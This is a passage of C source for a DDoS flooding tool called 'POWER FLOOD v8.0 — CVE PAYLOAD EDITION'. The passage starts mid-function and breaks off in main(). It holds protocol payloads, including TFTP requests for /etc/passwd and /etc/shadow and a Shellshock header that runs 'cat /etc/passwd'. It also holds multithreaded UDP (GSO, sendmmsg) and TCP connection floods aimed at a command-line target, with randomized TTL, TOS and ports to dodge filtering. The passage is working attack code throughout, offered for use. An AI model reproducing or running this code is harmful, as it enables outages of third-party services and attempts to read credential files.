    const unsigned char l2tp[] = "\xc8\x02\x00\x3e\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x08\x00\x00\x00\x00\x00\x01\x00\x04\x00\x00\x00\x02\x00\x06\x00\x00\x00\x03\x00\x08\x00\x00\x00\x04\x00\x06\x00\x00\x00\x05\x00\x06\x00\x00\x00\x06\x00\x08\x00\x00\x00\x07\x00\x06\x00\x00";
    add_payload(l2tp, sizeof(l2tp) - 1);

    /* VXLAN — VXLAN Network Identifier probe */
    const unsigned char vxlan[] = "\x08\x00\x00\x00\x00\x00\x00\x01\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(vxlan, sizeof(vxlan) - 1);

    /* DHCP Discover */
    unsigned char dhcp[300];
    memset(dhcp, 0, sizeof(dhcp));
    dhcp[0] = 0x01; dhcp[1] = 0x01; dhcp[2] = 0x06; dhcp[3] = 0x00;
    dhcp[236] = 0x63; dhcp[237] = 0x82; dhcp[238] = 0x53; dhcp[239] = 0x63;
    dhcp[240] = 0x35; dhcp[241] = 0x01; dhcp[242] = 0x01;
    dhcp[243] = 0xff;
    add_payload(dhcp, 244);

    /* DHCPv6 Solicit */
    unsigned char dhcpv6[128];
    memset(dhcpv6, 0, sizeof(dhcpv6));
    dhcpv6[0] = 0x01; dhcpv6[1] = 0x10; dhcpv6[2] = 0x11; dhcpv6[3] = 0x22;
    add_payload(dhcpv6, 48);

    /* TFTP Read Request */
    const unsigned char tftp[] = "\x00\x01\x2f\x65\x74\x63\x2f\x70\x61\x73\x73\x77\x64\x00\x6f\x63\x74\x65\x74\x00";
    add_payload(tftp, sizeof(tftp) - 1);

    /* TFTP Read Request — /etc/shadow */
    const unsigned char tftp2[] = "\x00\x01\x2f\x65\x74\x63\x2f\x73\x68\x61\x64\x6f\x77\x00\x6f\x63\x74\x65\x74\x00";
    add_payload(tftp2, sizeof(tftp2) - 1);

    /* Ubiquiti Discovery */
    const unsigned char ubnt[] = "\x01\x00\x00\x00";
    add_payload(ubnt, sizeof(ubnt) - 1);

    /* DVR/CCTV Discovery */
    const unsigned char dvr[] = "\xff\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00\x00";
    add_payload(dvr, sizeof(dvr) - 1);

    /* SIP OPTIONS */
    const char sip[] = "OPTIONS sip:test@target SIP/2.0\r\n"
        "Via: SIP/2.0/UDP 1.1.1.1:5060\r\n"
        "From: <sip:test@1.1.1.1>;tag=abcd\r\n"
        "To: <sip:test@target>\r\n"
        "Call-ID: abcdef@1.1.1.1\r\n"
        "CSeq: 1 OPTIONS\r\n"
        "Max-Forwards: 70\r\n"
        "Content-Length: 0\r\n\r\n";
    add_payload((unsigned char *)sip, strlen(sip));

    /* SIP REGISTER */
    const char sip_reg[] = "REGISTER sip:target SIP/2.0\r\n"
        "Via: SIP/2.0/UDP 1.1.1.1:5060\r\n"
        "From: <sip:admin@target>;tag=abc\r\n"
        "To: <sip:admin@target>\r\n"
        "Call-ID: xyz@1.1.1.1\r\n"
        "CSeq: 1 REGISTER\r\n"
        "Contact: <sip:admin@1.1.1.1>\r\n"
        "Content-Length: 0\r\n\r\n";
    add_payload((unsigned char *)sip_reg, strlen(sip_reg));

    /* SIP INVITE */
    const char sip_invite[] = "INVITE sip:target SIP/2.0\r\n"
        "Via: SIP/2.0/UDP 1.1.1.1:5060\r\n"
        "From: <sip:admin@target>;tag=abc\r\n"
        "To: <sip:target@target>\r\n"
        "Call-ID: inv@1.1.1.1\r\n"
        "CSeq: 1 INVITE\r\n"
        "Content-Type: application/sdp\r\n"
        "Content-Length: 0\r\n\r\n";
    add_payload((unsigned char *)sip_invite, strlen(sip_invite));

    /* IPMI RMCP GetChannelAuth */
    const unsigned char ipmi[] = "\x06\x00\xff\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x09\x20\x18\xc8\x81\x00\x38\x8e\x04\xb5";
    add_payload(ipmi, sizeof(ipmi) - 1);

    /* IPMI Get Channel Cipher */
    const unsigned char ipmi2[] = "\x06\x00\xff\x07\x00\x00\x00\x00\x00\x00\x00\x00\x00\x09\x20\x18\x00\x00\x00\x00\x00\x00\x00";
    add_payload(ipmi2, sizeof(ipmi2) - 1);

    /* Steam Server Query */
    const unsigned char steam[] = "\xff\xff\xff\xff\x54\x53\x6f\x75\x72\x63\x65\x20\x45\x6e\x67\x69\x6e\x65\x20\x51\x75\x65\x72\x79\x00";
    add_payload(steam, sizeof(steam) - 1);

    /* Valve A2S_INFO */
    const unsigned char valve_a2s[] = "\xff\xff\xff\xff\x54Source Engine Query\x00";
    add_payload(valve_a2s, sizeof(valve_a2s));

    /* Minecraft Server List Ping */
    const unsigned char mc_ping[] = "\xFE\x01";
    add_payload(mc_ping, sizeof(mc_ping) - 1);

    /* Minecraft Legacy Ping */
    const unsigned char mc_legacy[] = "\xfe\x01\xfa\x00\x0b\x00\x4d\x00\x69\x00\x6e\x00\x65\x00\x63\x00\x72\x00\x61\x00\x66\x00\x74\x00\x20\x00\x50\x00\x69\x00\x6e\x00\x67\x00";
    add_payload(mc_legacy, sizeof(mc_legacy) - 1);

    /* Quake3 getstatus */
    const unsigned char q3status[] = "\xFF\xFF\xFF\xFFgetstatus";
    add_payload(q3status, sizeof(q3status) - 1);

    /* Quake3 getinfo */
    const unsigned char q3info[] = "\xFF\xFF\xFF\xFFgetinfo";
    add_payload(q3info, sizeof(q3info) - 1);

    /* DayZ Query */
    const unsigned char dayz[] = "\xff\xff\xff\xff\x00\xff\xff\xff\xff";
    add_payload(dayz, sizeof(dayz) - 1);

    /* Rust Query */
    const unsigned char rust_query[] = "\xff\xff\xff\xff\x01\x00\x00\x00";
    add_payload(rust_query, sizeof(rust_query) - 1);

    /* ARK Query */
    const unsigned char ark_query[] = "\xff\xff\xff\xff\x01";
    add_payload(ark_query, sizeof(ark_query) - 1);

    /* HTTP Probe */
    const unsigned char http_probe[] = "GET /cdn-cgi/trace HTTP/1.1\r\nHost: example.com\r\n\r\n";
    add_payload(http_probe, sizeof(http_probe) - 1);

    /* ============================================================
     *  SECTION 4: RANDOM JUNK PAYLOADS (fill remaining slots)
     * ============================================================ */
    seed_rng(getpid());
    int remaining = MAX_PAYLOADS - total_payloads;
    for (int i = 0; i < remaining; i++) {
        int len;
        uint64_t r = fast_rand() % 100;
        if (r < 60)      len = MAX_PACKET_SIZE;
        else if (r < 85)  len = 1000 + (int)(fast_rand() % 472);
        else               len = 200 + (int)(fast_rand() % 800);

        uint64_t v = fast_rand();
        char *p = payloads[total_payloads];
        int j = 0;
        for (; j + 8 <= len; j += 8) {
            v ^= v << 13; v ^= v >> 7; v ^= v << 17;
            *(uint64_t *)(p + j) = v;
        }
        for (; j < len; j++) {
            p[j] = (char)(v >> (8 * (j & 7)));
        }
        payload_lens[total_payloads] = len;
        total_payloads++;
    }
}

/* ==================== TCP PAYLOADS ==================== */
static const char *tcp_http_payloads[] = {
    "GET / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n",
    "GET /index.html HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: text/html\r\nConnection: keep-alive\r\n\r\n",
    "GET /api/v1/status HTTP/1.1\r\nHost: %s\r\nUser-Agent: curl/7.88.1\r\nAccept: application/json\r\nConnection: keep-alive\r\n\r\n",
    "POST /api/data HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nContent-Length: 65536\r\nConnection: keep-alive\r\n\r\n",
    "HEAD / HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nAccept: */*\r\nConnection: keep-alive\r\n\r\n",
    "GET /wp-login.php HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nConnection: keep-alive\r\n\r\n",
    "GET /admin HTTP/1.1\r\nHost: %s\r\nUser-Agent: Mozilla/5.0\r\nConnection: keep-alive\r\n\r\n",
    "GET /cgi-bin/test.cgi HTTP/1.1\r\nHost: %s\r\nUser-Agent: () { :; }; /bin/bash -c 'cat /etc/passwd'\r\nConnection: keep-alive\r\n\r\n",
};
#define NUM_HTTP_PAYLOADS (sizeof(tcp_http_payloads) / sizeof(tcp_http_payloads[0]))

#define TCP_PAYLOAD_SLOTS  64
#define TCP_PAYLOAD_SIZE   131072
static char tcp_payloads[TCP_PAYLOAD_SLOTS][TCP_PAYLOAD_SIZE] __attribute__((aligned(64)));
static int  tcp_payload_lens[TCP_PAYLOAD_SLOTS] __attribute__((aligned(64)));
static int  tcp_total_payloads = 0;

static void generate_tcp_payloads(const char *target_ip) {
    tcp_total_payloads = 0;
    for (int i = 0; i < (int)NUM_HTTP_PAYLOADS && tcp_total_payloads < TCP_PAYLOAD_SLOTS; i++) {
        int hlen = snprintf(tcp_payloads[tcp_total_payloads], 512, tcp_http_payloads[i], target_ip);
        if (hlen < 0) hlen = 0;
        int body = TCP_PAYLOAD_SIZE - hlen;
        if (body > 0) {
            uint64_t v = (uint64_t)i * 0xdeadbeefcafeULL;
            char *p = tcp_payloads[tcp_total_payloads] + hlen;
            for (int j = 0; j < body; j += 8) {
                v ^= v << 13; v ^= v >> 7; v ^= v << 17;
                *(uint64_t *)(p + j) = v;
            }
        }
        tcp_payload_lens[tcp_total_payloads] = TCP_PAYLOAD_SIZE;
        tcp_total_payloads++;
    }
    while (tcp_total_payloads < TCP_PAYLOAD_SLOTS) {
        uint64_t v = (uint64_t)tcp_total_payloads * 0xfeedface12345ULL ^ (uint64_t)getpid();
        for (int j = 0; j < TCP_PAYLOAD_SIZE; j += 8) {
            v ^= v << 13; v ^= v >> 7; v ^= v << 17;
            *(uint64_t *)(tcp_payloads[tcp_total_payloads] + j) = v;
        }
        tcp_payload_lens[tcp_total_payloads] = TCP_PAYLOAD_SIZE;
        tcp_total_payloads++;
    }
}

/* ==================== CPU AFFINITY ==================== */
static void bind_core(int core_id) {
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(core_id % sysconf(_SC_NPROCESSORS_ONLN), &cpuset);
    pthread_setaffinity_np(pthread_self(), sizeof(cpu_set_t), &cpuset);
}

/* ==================== UDP SOCKET ==================== */
static int udp_make_sock(const char *ip, int port, int sock_idx) {
    int s = socket(AF_INET, SOCK_DGRAM | SOCK_NONBLOCK, 0);
    if (s < 0) return -1;

    int reuse = 1;
    setsockopt(s, SOL_SOCKET, SO_REUSEADDR, &reuse, sizeof(reuse));
    setsockopt(s, SOL_SOCKET, SO_REUSEPORT, &reuse, sizeof(reuse));

    int sndbuf = SNDBUF_SIZE;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    int zc = 1;
    setsockopt(s, SOL_SOCKET, SO_ZEROCOPY, &zc, sizeof(zc));

    /* Random source port */
    struct sockaddr_in src;
    memset(&src, 0, sizeof(src));
    src.sin_family = AF_INET;
    uint16_t sport = (uint16_t)(1024 + ((sock_idx * 7919 + (int)(time(NULL) & 0xFFFF)) % 64511));
    src.sin_port = htons(sport);
    src.sin_addr.s_addr = INADDR_ANY;
    bind(s, (struct sockaddr *)&src, sizeof(src));

    /* Randomize TTL */
    int ttl = 32 + (sock_idx * 13 % 96);
    setsockopt(s, IPPROTO_IP, IP_TTL, &ttl, sizeof(ttl));

    /* Rotate TOS/DSCP */
    static const int tos_vals[] = {0x00, 0x10, 0x28, 0x48, 0x68, 0xB8, 0xE0, 0x04};
    int tos = tos_vals[sock_idx % 8];
    setsockopt(s, IPPROTO_IP, IP_TOS, &tos, sizeof(tos));

    /* Disable PMTU */
    int pmtu = IP_PMTUDISC_DONT;
    setsockopt(s, IPPROTO_IP, IP_MTU_DISCOVER, &pmtu, sizeof(pmtu));

    /* Busy poll */
    int busy_poll = 80;
    setsockopt(s, SOL_SOCKET, SO_BUSY_POLL, &busy_poll, sizeof(busy_poll));

    /* Connect */
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    int dport = (port == 0) ? (1 + (sock_idx * 31337 % 65534)) : port;
    dst.sin_port = htons(dport);
    inet_pton(AF_INET, ip, &dst.sin_addr);
    connect(s, (struct sockaddr *)&dst, sizeof(dst));

    return s;
}

/* ==================== GSO FLOOD ==================== */
static void flood_gso(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = udp_make_sock(cfg->ip_target, cfg->port, thread_id * SOCKETS_PER_THREAD + s);
        if (socks[s] < 0) socks[s] = (s > 0) ? socks[0] : socket(AF_INET, SOCK_DGRAM, 0);
    }

    int seg_size = cfg->packet_size;
    if (seg_size > GSO_SEGMENT_SIZE) seg_size = GSO_SEGMENT_SIZE;
    int total_size = GSO_BATCH_SIZE;

    char *gso_buf[3];
    for (int i = 0; i < 3; i++) {
        gso_buf[i] = (char *)aligned_alloc(64, total_size);
        if (!gso_buf[i]) { for (int j = 0; j < i; j++) free(gso_buf[j]); return; }
    }
    int cur_buf = 0;

    for (int b = 0; b < 3; b++) {
        int offset = 0;
        while (offset < total_size) {
            int idx = next_payload_idx();
            int len = payload_lens[idx];
            if (len > seg_size) len = seg_size;
            if (offset + len > total_size) len = total_size - offset;
            memcpy(gso_buf[b] + offset, payloads[idx], len);
            int padded = seg_size;
            if (offset + padded > total_size) padded = total_size - offset;
            if (padded > len) memset(gso_buf[b] + offset + len, 0, padded - len);
            offset += padded;
        }
    }

    char control[CMSG_SPACE(sizeof(uint16_t))];
    struct iovec iov;
    struct msghdr msg;
    memset(&msg, 0, sizeof(msg));
    msg.msg_iov = &iov;
    msg.msg_iovlen = 1;
    msg.msg_control = control;
    msg.msg_controllen = sizeof(control);

    struct cmsghdr *cm = CMSG_FIRSTHDR(&msg);
    cm->cmsg_level = SOL_UDP;
    cm->cmsg_type = UDP_SEGMENT;
    cm->cmsg_len = CMSG_LEN(sizeof(uint16_t));
    *((uint16_t *)CMSG_DATA(cm)) = seg_size;

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;
    int mutate_counter = 0;
    uint64_t mutate_key = fast_rand();

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;

            int fill = (cur_buf + 2) % 3;
            int offset = 0;
            while (offset < total_size) {
                int idx = next_payload_idx();
                int len = payload_lens[idx];
                if (len > seg_size) len = seg_size;
                if (offset + len > total_size) len = total_size - offset;
                memcpy(gso_buf[fill] + offset, payloads[idx], len);
                int padded = seg_size;
                if (offset + padded > total_size) padded = total_size - offset;
                offset += padded;
            }
        }

        iov.iov_base = gso_buf[cur_buf];
        iov.iov_len = total_size;
        for (int g = 0; g < GSO_SENDS_PER_LOOP; g++) {
            if (++mutate_counter >= MUTATE_INTERVAL) {
                mutate_counter = 0;
                mutate_key = fast_rand();
                mutate_payload(gso_buf[cur_buf], seg_size < 32 ? seg_size : 32, mutate_key);
            }
            int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
            sock_idx++;
            if (sendmsg(cur_sock, &msg, MSG_DONTWAIT | MSG_ZEROCOPY) < 0) {
                sendmsg(cur_sock, &msg, MSG_DONTWAIT);
            }
        }
        cur_buf = (cur_buf + 1) % 3;
    }

    for (int i = 0; i < 3; i++) free(gso_buf[i]);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== SENDMMSG FLOOD ==================== */
static void flood_sendmmsg(config_t *cfg, int thread_id) {
    int socks[SOCKETS_PER_THREAD];
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) {
        socks[s] = udp_make_sock(cfg->ip_target, cfg->port, thread_id * SOCKETS_PER_THREAD + s);
        if (socks[s] < 0) socks[s] = (s > 0) ? socks[0] : socket(AF_INET, SOCK_DGRAM, 0);
    }

    int burst = cfg->burst_size;
    if (burst > MAX_BURST) burst = MAX_BURST;

    struct iovec *iov = (struct iovec *)aligned_alloc(64, burst * sizeof(struct iovec));
    struct mmsghdr *msgs = (struct mmsghdr *)aligned_alloc(64, burst * sizeof(struct mmsghdr));
    if (!iov || !msgs) { free(iov); free(msgs); return; }

    for (int i = 0; i < burst; i++) {
        msgs[i].msg_hdr.msg_iov = &iov[i];
        msgs[i].msg_hdr.msg_iovlen = 1;
    }

    /* Pre-compute payload indices in batch to reduce per-iteration overhead */
    int *idx_cache = (int *)aligned_alloc(64, burst * sizeof(int));

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int sock_idx = 0;
    int loop_count = 0;

    while (1) {
        if (++loop_count >= TIME_CHECK_INTERVAL) {
            loop_count = 0;
            clock_gettime(CLOCK_MONOTONIC, &ts);
            if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;
        }

        /* Pre-compute all indices with deep prefetch */
        for (int i = 0; i < burst; i++) {
            idx_cache[i] = next_payload_idx();
            if (i + PREFETCH_DEPTH < burst) {
                __builtin_prefetch(payloads[idx_cache[i + PREFETCH_DEPTH]], 0, 1);
                __builtin_prefetch(&payload_lens[idx_cache[i + PREFETCH_DEPTH]], 0, 1);
            }
        }

        /* Fill iovec from pre-computed cache */
        for (int i = 0; i < burst; i++) {
            int idx = idx_cache[i];
            int len = payload_lens[idx];
            if (len > cfg->packet_size) len = cfg->packet_size;
            iov[i].iov_base = payloads[idx];
            iov[i].iov_len  = len;
        }

        /* Dispatch across sockets */
        int msgs_per_sock = burst / SENDMMSG_SOCKS;
        for (int si = 0; si < SENDMMSG_SOCKS; si++) {
            int cur_sock = socks[sock_idx & (SOCKETS_PER_THREAD - 1)];
            sock_idx++;
            int off = si * msgs_per_sock;
            int cnt = (si == SENDMMSG_SOCKS - 1) ? (burst - off) : msgs_per_sock;

            int sent = 0;
            while (sent < cnt) {
                int r = sendmmsg(cur_sock, &msgs[off + sent], cnt - sent, MSG_DONTWAIT);
                if (r <= 0) break;
                sent += r;
            }
        }
    }

    free(idx_cache);
    free(iov);
    free(msgs);
    for (int s = 0; s < SOCKETS_PER_THREAD; s++) close(socks[s]);
}

/* ==================== TCP FLOOD ENGINE ==================== */
#define TCP_CONN_PER_THREAD  4096
#define TCP_EPOLL_EVENTS     512
#define TCP_FASTOPEN_LEN     256
#define WRITEV_BATCH_SIZE    64

static inline int tcp_new_conn(int epfd, const struct sockaddr_in *dst, config_t *cfg) {
    int s = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (s < 0) return -1;

    struct linger lg = {.l_onoff = 1, .l_linger = 0};
    setsockopt(s, SOL_SOCKET, SO_LINGER, &lg, sizeof(lg));

    int one = 1;
    setsockopt(s, SOL_SOCKET,  SO_REUSEADDR,  &one, sizeof(one));
    setsockopt(s, SOL_SOCKET,  SO_REUSEPORT,  &one, sizeof(one));
    setsockopt(s, SOL_SOCKET,  SO_KEEPALIVE,  &one, sizeof(one));
    setsockopt(s, IPPROTO_TCP, TCP_NODELAY,   &one, sizeof(one));
    setsockopt(s, IPPROTO_TCP, TCP_QUICKACK,  &one, sizeof(one));

    int tfo = TCP_FASTOPEN_LEN;
    setsockopt(s, IPPROTO_TCP, TCP_FASTOPEN, &tfo, sizeof(tfo));

    int busy_poll = 80;
    setsockopt(s, SOL_SOCKET, SO_BUSY_POLL, &busy_poll, sizeof(busy_poll));

    int cork = 1;
    setsockopt(s, IPPROTO_TCP, TCP_CORK, &cork, sizeof(cork));

    int sndbuf = 8 * 1024 * 1024;
    setsockopt(s, SOL_SOCKET, SO_SNDBUF, &sndbuf, sizeof(sndbuf));

    int wclamp = 2 * 1024 * 1024;
    setsockopt(s, IPPROTO_TCP, TCP_WINDOW_CLAMP, &wclamp, sizeof(wclamp));

    int r = connect(s, (struct sockaddr *)dst, sizeof(*dst));
    if (r < 0 && errno != EINPROGRESS) { close(s); return -1; }

    struct epoll_event ev;
    ev.events  = EPOLLOUT | EPOLLET | EPOLLERR | EPOLLHUP | EPOLLRDHUP;
    ev.data.fd = s;
    if (epoll_ctl(epfd, EPOLL_CTL_ADD, s, &ev) < 0) { close(s); return -1; }
    return s;
}

static void flood_tcp(config_t *cfg, int thread_id) {
    struct sockaddr_in dst;
    memset(&dst, 0, sizeof(dst));
    dst.sin_family = AF_INET;
    dst.sin_port   = htons(cfg->port);
    inet_pton(AF_INET, cfg->ip_target, &dst.sin_addr);

    struct timespec ts;
    clock_gettime(CLOCK_MONOTONIC, &ts);
    uint64_t end_ns = (uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec
                    + (uint64_t)cfg->duration * 1000000000ULL;

    int epfd = epoll_create1(EPOLL_CLOEXEC);
    if (epfd < 0) return;

    int active = 0;
    for (int i = 0; i < TCP_CONN_PER_THREAD; i++) {
        if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
    }

    struct epoll_event events[TCP_EPOLL_EVENTS];
    struct iovec writev_iov[WRITEV_BATCH_SIZE];

    while (1) {
        clock_gettime(CLOCK_MONOTONIC, &ts);
        if ((uint64_t)ts.tv_sec * 1000000000ULL + (uint64_t)ts.tv_nsec >= end_ns) break;

        int timeout_ms = (active == 0) ? 0 : 1;
        int n = epoll_wait(epfd, events, TCP_EPOLL_EVENTS, timeout_ms);
        if (n < 0) { if (errno == EINTR) continue; break; }

        for (int i = 0; i < n; i++) {
            int fd = events[i].data.fd;
            uint32_t ev = events[i].events;

            if (ev & (EPOLLERR | EPOLLHUP | EPOLLRDHUP)) {
                epoll_ctl(epfd, EPOLL_CTL_DEL, fd, NULL);
                close(fd);
                active--;
                if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
                continue;
            }

            if (ev & EPOLLOUT) {
                int dead = 0;
                int uncork = 0;
                setsockopt(fd, IPPROTO_TCP, TCP_CORK, &uncork, sizeof(uncork));

                int batch_count = 0;
                while (!dead && batch_count < WRITEV_BATCH_SIZE) {
                    int pidx = (int)(fast_rand() % (uint64_t)tcp_total_payloads);
                    writev_iov[batch_count].iov_base = tcp_payloads[pidx];
                    writev_iov[batch_count].iov_len = tcp_payload_lens[pidx];
                    batch_count++;
                }

                if (batch_count > 0) {
                    ssize_t sent = writev(fd, writev_iov, batch_count);
                    if (sent < 0 && errno != EAGAIN && errno != EWOULDBLOCK) {
                        epoll_ctl(epfd, EPOLL_CTL_DEL, fd, NULL);
                        close(fd);
                        active--;
                        if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
                        dead = 1;
                    }
                }

                if (!dead) {
                    int cork = 1;
                    setsockopt(fd, IPPROTO_TCP, TCP_CORK, &cork, sizeof(cork));
                    struct epoll_event re;
                    re.events  = EPOLLOUT | EPOLLET | EPOLLERR | EPOLLHUP | EPOLLRDHUP;
                    re.data.fd = fd;
                    epoll_ctl(epfd, EPOLL_CTL_MOD, fd, &re);
                }
            }
        }

        int tries = 0;
        while (active < TCP_CONN_PER_THREAD && tries < 128) {
            if (tcp_new_conn(epfd, &dst, cfg) >= 0) active++;
            else tries++;
            if (tries >= 32 && active == 0) break;
        }
    }
    close(epfd);
}

/* ==================== THREAD ENTRY ==================== */
void* flood_thread(void *arg) {
    thread_arg_t *thread = (thread_arg_t *)arg;
    config_t *cfg = thread->cfg;

    bind_core(thread->thread_id);
    seed_rng(thread->thread_id + thread->process_id * 10000);
    init_lfsr();

    if (thread->use_tcp) {
        flood_tcp(cfg, thread->thread_id);
    } else {
        if (cfg->use_gso) {
            flood_gso(cfg, thread->thread_id);
        } else {
            flood_sendmmsg(cfg, thread->thread_id);
        }
    }
    return NULL;
}

/* ==================== RUN FLOOD ==================== */
void run_flood(config_t *cfg, int process_id) {
    pthread_t tid[MAX_THREADS];
    thread_arg_t args[MAX_THREADS];

    int total_threads = cfg->threads;
    int tcp_threads = 0;
    int udp_threads = total_threads;

    if (cfg->attack_mode == MODE_TCP) {
        tcp_threads = total_threads; udp_threads = 0;
    } else if (cfg->attack_mode == MODE_BOTH) {
        tcp_threads = total_threads / 2;
        udp_threads = total_threads - tcp_threads;
        if (tcp_threads < 1) tcp_threads = 1;
        if (udp_threads < 1) udp_threads = 1;
    }

    for (int i = 0; i < total_threads; i++) {
        args[i].cfg = cfg;
        args[i].thread_id = i;
        args[i].process_id = process_id;
        args[i].use_tcp = (i >= udp_threads) ? 1 : 0;
        pthread_create(&tid[i], NULL, flood_thread, &args[i]);
    }
    for (int i = 0; i < total_threads; i++) pthread_join(tid[i], NULL);
}

/* ==================== GSO CHECK ==================== */
static int check_gso_support(void) {
    int sock = socket(AF_INET, SOCK_DGRAM, 0);
    if (sock < 0) return 0;
    uint16_t val = 1472;
    int ret = setsockopt(sock, SOL_UDP, UDP_SEGMENT, &val, sizeof(val));
    close(sock);
    return (ret == 0);
}

static int parse_mode(const char *str) {
    if (!str) return MODE_UDP;
    if (strcasecmp(str, "udp") == 0) return MODE_UDP;
    if (strcasecmp(str, "tcp") == 0) return MODE_TCP;
    if (strcasecmp(str, "both") == 0) return MODE_BOTH;
    return MODE_UDP;
}

static const char* mode_str(int mode) {
    switch (mode) {
        case MODE_UDP:  return "UDP only";
        case MODE_TCP:  return "TCP only";
        case MODE_BOTH: return "UDP + TCP";
        default:        return "Unknown";
    }
}

static const char* udp_method_str(config_t *cfg) {
    if (cfg->use_gso) return "GSO (~44 pkts/syscall, triple-buffer)";
    return "sendmmsg (batch 4096, 256 sockets/thread)";
}

/* ==================== MAIN ==================== */
int main(int argc, char *argv[]) {
    signal(SIGPIPE, SIG_IGN);

    struct rlimit rl;
    getrlimit(RLIMIT_NOFILE, &rl);
    rl.rlim_cur = (rl.rlim_max == RLIM_INFINITY || rl.rlim_max > 2097152)
                  ? 2097152 : rl.rlim_max;
    setrlimit(RLIMIT_NOFILE, &rl);

    mlockall(MCL_CURRENT | MCL_FUTURE);

    if (argc < 4) {
        printf("Usage: %s <ip> <port> <duration> [mode] [pkt_size] [burst] [threads] [processes]\n\n", argv[0]);
        printf("Modes: udp | tcp | both\n\n");
        printf("UDP: GSO triple-buffer | sendmmsg batch 4096 | 256 sockets/thread\n");
        printf("TCP: epoll ET | 4096 conns/thread | writev batch 64 | TFO+CORK\n");
        printf("CVE payloads: 80+ protocols (memcached/NTP/DNS/CLDAP/SSDP/SNMP...)\n");
        printf("System: 512MB sndbuf | 2M fd limit | mlockall | LFSR index\n");
        return 1;
    }

    config_t cfg;
    memset(&cfg, 0, sizeof(cfg));
    strncpy(cfg.ip_target, argv[1], sizeof(cfg.ip_target) - 1);
    cfg.port = atoi(argv[2]);
    cfg.duration = atoi(argv[3]);
    cfg.attack_mode = (argc >= 5) ? parse_mode(argv[4]) : MODE_UDP;
    cfg.packet_size = (argc >= 6) ? atoi(argv[5]) : MAX_PACKET_SIZE;
    cfg.burst_size = (argc >= 7) ? atoi(argv[6]) : MAX_BURST;

    int nproc = sysconf(_SC_NPROCESSORS_ONLN);
    cfg.threads = (argc >= 8) ? atoi(argv[7]) : nproc;
    if (cfg.threads > MAX_THREADS) cfg.threads = MAX_THREADS;
    if (cfg.threads < 1) cfg.threads = 1;

    cfg.num_processes = (argc >= 9) ? atoi(argv[8]) : nproc;
    if (cfg.num_processes > 256) cfg.num_processes = 256;
    if (cfg.num_processes < 1) cfg.num_processes = 1;

    cfg.use_gso = (cfg.attack_mode != MODE_TCP) ? check_gso_support() : 0;

    int tcp_threads = 0, udp_threads = cfg.threads;
    if (cfg.attack_mode == MODE_TCP) {
        tcp_threads = cfg.threads; udp_threads = 0;
    } else if (cfg.attack_mode == MODE_BOTH) {
        tcp_threads = cfg.threads / 2;
        udp_threads = cfg.threads - tcp_threads;
    }

    int total_udp_sockets = cfg.num_processes * udp_threads * SOCKETS_PER_THREAD;
    int total_tcp_conns   = cfg.num_processes * tcp_threads * TCP_CONN_PER_THREAD;

    printf("╔══════════════════════════════════════════════════╗\n");
    printf("║      POWER FLOOD v8.0 — CVE PAYLOAD EDITION     ║\n");
    printf("╠══════════════════════════════════════════════════╣\n");
    printf("║ Target     : %-35s║\n", cfg.ip_target);
    printf("║ Port       : %-35d║\n", cfg.port);
    printf("║ Duration   : %-33ds ║\n", cfg.duration);
    printf("║ Mode       : %-35s║\n", mode_str(cfg.attack_mode));
    printf("║ Processes  : %-35d║\n", cfg.num_processes);
    printf("║ Threads    : %-25d(total) ║\n", cfg.threads);
    if (cfg.attack_mode == MODE_BOTH) {
        printf("║   UDP Thds : %-35d║\n", udp_threads);
        printf("║   TCP Thds : %-35d║\n", tcp_threads);
    }
    if (cfg.attack_mode != MODE_TCP) {
        printf("║ Pkt Size   : %-33dB ║\n", cfg.packet_size);
        printf("║ UDP Sockets: %-35d║\n", total_udp_sockets);
        printf("║ UDP Engine : %-35s║\n", udp_method_str(&cfg));
        printf("║ Burst      : %-35d║\n", cfg.burst_size);
    }
    if (cfg.attack_mode != MODE_UDP) {
        printf("║ TCP Conns  : %-35d║\n", total_tcp_conns);
